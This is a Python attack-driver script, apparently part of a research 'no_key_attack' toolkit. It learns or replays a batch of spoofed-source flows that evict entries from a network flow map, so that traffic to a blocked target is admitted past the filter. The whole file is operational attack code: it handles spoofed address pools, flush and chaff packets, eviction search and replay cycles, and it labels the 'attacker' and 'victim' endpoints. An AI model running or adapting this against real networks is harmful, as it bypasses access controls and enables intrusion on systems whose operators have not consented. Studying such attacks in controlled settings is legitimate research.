#!/usr/bin/env python3
"""Learn or replay an eviction batch through the admission oracle."""

import argparse
import ipaddress
import json
import math
import sys
from dataclasses import asdict
from pathlib import Path

from no_key_attack.candidate_pool import source_pool
from no_key_attack.network_oracle import (
    NetworkOracle,
    OracleError,
    addresses,
    candidates,
)
from no_key_attack.oracle_profile import (
    add_profile_options,
    resolve_oracle_settings,
    settings_document,
)


def parser():
    cli = argparse.ArgumentParser(description=__doc__)
    cli.add_argument("mode", choices=("learn", "replay"))
    cli.add_argument("--interface")
    cli.add_argument("--source", help="reply-capable attacker IPv4 address")
    cli.add_argument("--destination")
    cli.add_argument("--source-port", type=int)
    cli.add_argument("--destination-port", type=int)
    cli.add_argument("--chaff-port", type=int)
    cli.add_argument("--candidate-network", default="10.100.0.0/16")
    cli.add_argument("--flush-network")
    cli.add_argument("--flush-keys", type=int)
    cli.add_argument("--initial-keys", type=int, default=64)
    cli.add_argument("--max-keys", type=int, default=512)
    cli.add_argument("--repeats", type=int, default=3)
    cli.add_argument("--required", type=int, default=2)
    cli.add_argument("--confirm-repeats", type=int, default=5)
    cli.add_argument("--cycles", type=int, default=3)
    cli.add_argument("--seed", type=int)
    add_profile_options(cli)
    cli.add_argument("--set-file", type=Path, help="confirmed set from a learn run")
    cli.add_argument("--output", type=Path, required=True)
    return cli


def validate_arguments(args):
    for name in ("initial_keys", "max_keys", "repeats", "required", "confirm_repeats", "cycles"):
        if getattr(args, name) < 1:
            raise ValueError(f"--{name.replace('_', '-')} must be positive")
    if args.required > args.repeats:
        raise ValueError("--required must not exceed --repeats")
    if args.initial_keys > args.max_keys:
        raise ValueError("--initial-keys must not exceed --max-keys")
    if args.mode == "replay" and args.set_file is None:
        raise ValueError("replay requires --set-file")


def validate_source_pools(args, settings):
    candidate_network = addresses(args.candidate_network)
    flush_network = addresses(settings.flush_network)
    if candidate_network.overlaps(flush_network):
        raise ValueError("candidate and flush networks must not overlap")

    endpoints = (ipaddress.ip_address(settings.source), ipaddress.ip_address(settings.destination))
    if any(
        address in network
        for address in endpoints
        for network in (candidate_network, flush_network)
    ):
        raise ValueError("attacker and victim must be outside the spoofed source networks")
    if args.mode == "learn" and args.max_keys > candidate_network.num_addresses - 2:
        raise ValueError("candidate network is too small for --max-keys")


def load_set(path, args, settings):
    document = json.loads(path.read_text(encoding="utf-8"))
    flows, configuration = source_pool(document)
    expected = {
        "source": settings.source,
        "destination": settings.destination,
        "source_port": settings.source_port,
        "destination_port": settings.destination_port,
        "chaff_port": settings.chaff_port,
        "candidate_network": args.candidate_network,
    }
    for field, value in expected.items():
        if configuration.get(field) != value:
            raise ValueError(f"set file {field} differs from replay configuration")
    return flows


def discover(
    oracle,
    pool,
    initial_keys,
    max_keys,
    repeats,
    required,
    confirm_repeats,
    validator=None,
    flush_factor=None,
):
    count = initial_keys
    while True:
        # A flush smaller than the map only hides evictions, so it may grow with the batch
        if flush_factor is not None:
            oracle.settings.flush_keys = flush_factor * count
        if count == initial_keys and oracle.score([], "no-chaff-control", repeats, 1):
            raise OracleError("no-chaff control admitted a blocked target")

        selected = pool[:count]
        if oracle.score(selected, f"search-{count}", repeats, required):
            threshold = math.ceil(confirm_repeats * required / repeats)
            confirmed = oracle.score(selected, "confirm", confirm_repeats, threshold)
            if confirmed and (validator is None or validator(selected)):
                return selected
        if count == max_keys:
            kind = "stable evicting" if validator is not None else "evicting"
            raise OracleError(f"no {kind} batch found within --max-keys")
        count = min(max_keys, count * 2)


def main(argv=None):
    cli = parser()
    args = cli.parse_args(argv)
    try:
        validate_arguments(args)
        settings = resolve_oracle_settings(args, defaults={"flush_network": "10.200.0.0/13"})
        validate_source_pools(args, settings)
    except (OSError, ValueError, KeyError) as error:
        cli.error(str(error))

    oracle = None
    learned = []
    outcomes = []
    error_text = None
    try:
        if args.mode == "replay":
            learned = load_set(args.set_file, args, settings)
        oracle = NetworkOracle(settings)
        if args.mode == "learn":
            pool = candidates(
                args.candidate_network, args.max_keys, settings.seed, settings.chaff_port
            )

            def replayable(flows):
                nonlocal outcomes
                outcomes = oracle.cycle(flows, args.cycles, "replay-cycles")
                return len(outcomes) == args.cycles and all(outcomes)

            learned = discover(
                oracle,
                pool,
                args.initial_keys,
                args.max_keys,
                args.repeats,
                args.required,
                args.confirm_repeats,
                replayable,
            )
        else:
            outcomes = oracle.cycle(learned, args.cycles, "replay-cycles")
    except (OSError, ValueError, KeyError, OracleError, KeyboardInterrupt) as error:
        error_text = str(error) or type(error).__name__
    finally:
        if oracle is not None:
            oracle.close()

    complete = not error_text and len(outcomes) == args.cycles and all(outcomes)
    configuration = settings_document(settings)
    configuration["candidate_network"] = args.candidate_network
    output = {
        "schema_version": 1,
        "mode": args.mode,
        "status": "complete" if complete else "failed",
        "error": error_text,
        "set_confirmed": complete if args.mode == "learn" else None,
        "configuration": configuration,
        "learned_set": [asdict(flow) for flow in learned],
        "replay_admissions": outcomes,
        "observations": oracle.trials if oracle is not None else [],
        "total_packets_sent": oracle.sent_packets if oracle is not None else 0,
        "flush_sources_used": oracle.flush_sources if oracle is not None else 0,
        "rss_key_recovered": False,
    }
    try:
        with args.output.open("x", encoding="utf-8") as result:
            json.dump(output, result, indent=2)
            result.write("\n")
    except OSError as error:
        print(f"could not save {args.output}: {error}", file=sys.stderr)
        return 1

    if not complete:
        detail = error_text or "candidate set failed continuous replay"
        print(f"direct attack failed: {detail}; saved {args.output}", file=sys.stderr)
        return 1
    print(f"saved {len(learned)} tuples and {len(outcomes)} replay outcomes to {args.output}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
